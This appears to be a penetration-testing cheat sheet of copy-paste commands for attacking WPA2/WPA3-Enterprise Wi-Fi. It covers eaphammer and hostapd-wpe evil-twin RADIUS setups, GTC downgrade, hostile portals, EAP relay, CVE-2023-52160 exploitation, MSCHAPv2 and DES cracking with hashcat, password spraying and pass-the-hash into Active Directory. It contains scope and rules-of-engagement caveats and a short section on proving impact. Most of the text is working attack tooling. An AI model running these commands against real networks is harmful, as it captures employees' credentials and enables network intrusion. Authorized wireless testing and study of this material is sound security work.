# WPA2/WPA3-Enterprise (802.1X/EAP) Command Arsenal — `godmode-wpa-enterprise`

Exhaustive, copy-paste set for evil-twin RADIUS, GTC downgrade, EAP relay, and MSCHAPv2 cracking. You are capturing **real employee credentials** — authorized/in-scope SSIDs only, strict handling and destruction per ROE, tight window. The structural wins all hinge on **weak/absent client server-cert validation**.

Legend: `wlan0` = AP iface for the twin, `<CH>` = channel, `<ESSID>` = corporate SSID.

---

## 1. Identify the EAP method (decisive)

```bash
# AUTH MGT in airodump = Enterprise. Inspect EAP in a capture:
tshark -r cap.pcapng -Y "eap" -T fields -e eap.type -e eap.identity
#   eap.type: 13=EAP-TLS  25=PEAP  21=EAP-TTLS  6=EAP-GTC  4=MD5  43=EAP-FAST
# watch the server->client method negotiation (which methods offered/NAK'd)
tshark -r cap.pcapng -Y "eap.code==1 || eap.code==2" -T fields -e eap.code -e eap.type
```

| EAP type | Password? | Evil-twin outcome |
|---|---|---|
| EAP-TLS (13) | No (mutual X.509) | client checks server cert AND presents its own — rogue RADIUS can't impersonate; pivot to cert/endpoint theft |
| PEAP (25) | Yes (MSCHAPv2 inner) | if client doesn't validate server cert → capture MSCHAPv2 → crack. Most common & most attackable. CVE-2023-52160 may even skip phase-2. |
| EAP-TTLS (21) | Yes (PAP/MSCHAPv2 inner) | PAP inner = **cleartext**; MSCHAPv2 inner = crackable |
| EAP-GTC (6) | Yes (cleartext token) | the target of GTC-downgrade |

## 2. Evil-twin RADIUS — eaphammer

```bash
# generate a look-alike server cert (matching CN/org raises success on lax clients; raises detectability)
./eaphammer --cert-wizard

# stand up the twin and harvest creds
./eaphammer -i wlan0 --channel <CH> --auth wpa-eap --essid "<ESSID>" --creds
#   output per victim: EAP identity + hashcat-ready MSCHAPv2 line

# method negotiation control
./eaphammer -i wlan0 --channel <CH> --auth wpa-eap --essid "<ESSID>" --creds --negotiate gtc-downgrade   # cleartext if accepted
./eaphammer -i wlan0 --channel <CH> --auth wpa-eap --essid "<ESSID>" --creds --negotiate weakest          # try everything weakest-first

# combine with a captive/hostile portal after association (harvest more; stay in scope)
./eaphammer -i wlan0 --channel <CH> --essid "<ESSID>" --captive-portal
./eaphammer -i wlan0 --essid "<ESSID>" --hostile-portal

# known-beacons / MANA-style broadcast to lure clients advertising the SSID in probes
./eaphammer -i wlan0 --known-beacons --known-ssids-file ssids.txt
```

## 3. Evil-twin RADIUS — hostapd-wpe (the engine)

```bash
# /etc/hostapd-wpe/hostapd-wpe.conf key lines:
cat > hostapd-wpe.conf <<'EOF'
interface=wlan0
driver=nl80211
ssid=CorpWiFi
hw_mode=g
channel=6
wpa=2
wpa_key_mgmt=WPA-EAP
wpa_pairwise=CCMP
ieee8021x=1
eap_server=1
eap_user_file=/etc/hostapd-wpe/hostapd-wpe.eap_user
ca_cert=/etc/hostapd-wpe/certs/ca.pem
server_cert=/etc/hostapd-wpe/certs/server.pem
private_key=/etc/hostapd-wpe/certs/server.key
private_key_passwd=whatever
EOF
sudo hostapd-wpe hostapd-wpe.conf
# logs: username, MSCHAPv2 challenge, response, and an asleap/john/hashcat-ready line per victim
```

## 4. EAP relay (when creds are too strong to crack) — wpa_sycophant

```bash
# wpa_sycophant relays the victim's inner authentication (via hostapd-mana) to the REAL AP,
#   authenticating the ATTACKER's supplicant — no cracking needed. (SensePost, 2019)
# 1. run hostapd-mana evil-twin capturing the EAP exchange
# 2. run wpa_sycophant pointed at the real corporate AP, fed the relayed inner auth
#    see the SensePost post + repo for current config; both tools derive from hostapd-mana/wpa_supplicant
```

## 5. CVE-2023-52160 — PEAP phase-2 bypass (associate with no creds)

```bash
# Target: wpa_supplicant <=2.10, PEAP, no CA/server-name pinned (Android/Linux).
# A modified RADIUS returns EAP-TLV Success before phase-2; the supplicant associates to the rogue AP.
# Verify in capture: EAP-Success / protected-TLV success BEFORE any MSCHAPv2 exchange:
tshark -r cap.pcapng -Y "eap.code==3" -T fields -e eap.type
# Impact: victim joins YOUR network (intercept traffic, captive-portal phish) without leaking creds.
```

## 6. Crack captured MSCHAPv2

```bash
# hashcat: NetNTLMv1 / MSCHAPv2 == mode 5500
hashcat -m 5500 mschap.hash rockyou.txt -r rules/best66.rule
hashcat -m 5500 mschap.hash rockyou.txt -r rules/OneRuleToRuleThemAll.rule -w 3

# asleap: dictionary vs MSCHAPv2/LEAP challenge-response
asleap -C <challenge> -R <response> -W rockyou.txt

# NT-hash recovery (structural, Marlinspike/Hulton 2012; MSRC 2012-08-20):
#   NT hash (16 B) is zero-padded to 21 B and split into three 7-byte DES keys that each encrypt
#   the same 8-byte challenge hash. K1 and K2 are full 56-bit keys, found together in one 2^56
#   DES sweep; K3 carries only 2 unknown NT-hash bytes (2^16), so it falls instantly.
#   crack.sh, the hosted service for this, has been down since at least 2022 (OKIOK, 2024-04-22).
#   Self-hosted path with ntlmv1-multi + hashcat-utils (a full 2^56 search; plan for multi-GPU time):
ntlmv1-multi --mschapv2 '<capture in John MSCHAPv2 format>' --hashcat          # CT1/CT2 lines + CT3 (last 2 NT bytes)
hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset des.txt ?1?1?1?1?1?1?1?1   # DES (PT = $salt, key = $pass)
#   deskey_to_ntlm.pl (hashcat-utils) turns each DES key into 7 NT-hash bytes; append CT3 -> full NT hash
# Shuck against known NT hashes (breach lists, other captures) instead of passwords:
hashcat -m 27000 mschap.hash nt-candidates.txt                                  # NetNTLMv1 / NetNTLMv1+ESS (NT)
# Mandiant's 2026 Net-NTLMv1 rainbow tables need the fixed challenge 1122334455667788; MSCHAPv2's
#   challenge hash includes the client's random peer challenge (RFC 2759), so they do not apply here.
# The NT hash alone enables pass-the-hash into AD (coordinate with godmode-ad-recon and godmode-lateral-movement).
```

## 7. Online password spray (no evil-twin) — air-hammer / crEAP

```bash
# air-hammer: horizontal online guessing against the real 802.1X AP (one password, many users)
#   use ONLY with explicit scope + lockout awareness; it authenticates real accounts.
# crEAP: passively harvest EAP identities (usernames) from the air to build the user list first.
```

## 8. Proving impact (safe)

- PoC = valid in-scope creds (or the NT hash) from a **designated test account/device**, shown against an authorized auth check. Do **not** use real employee creds beyond proving capture.
- Screenshot the eaphammer/hostapd-wpe cred log (redact real usernames as agreed) with timestamps.
- For CVE-2023-52160: screenshot the test client associating to your twin with no phase-2 exchange.
- Destroy captured credentials per ROE; never reuse beyond proof-of-impact.
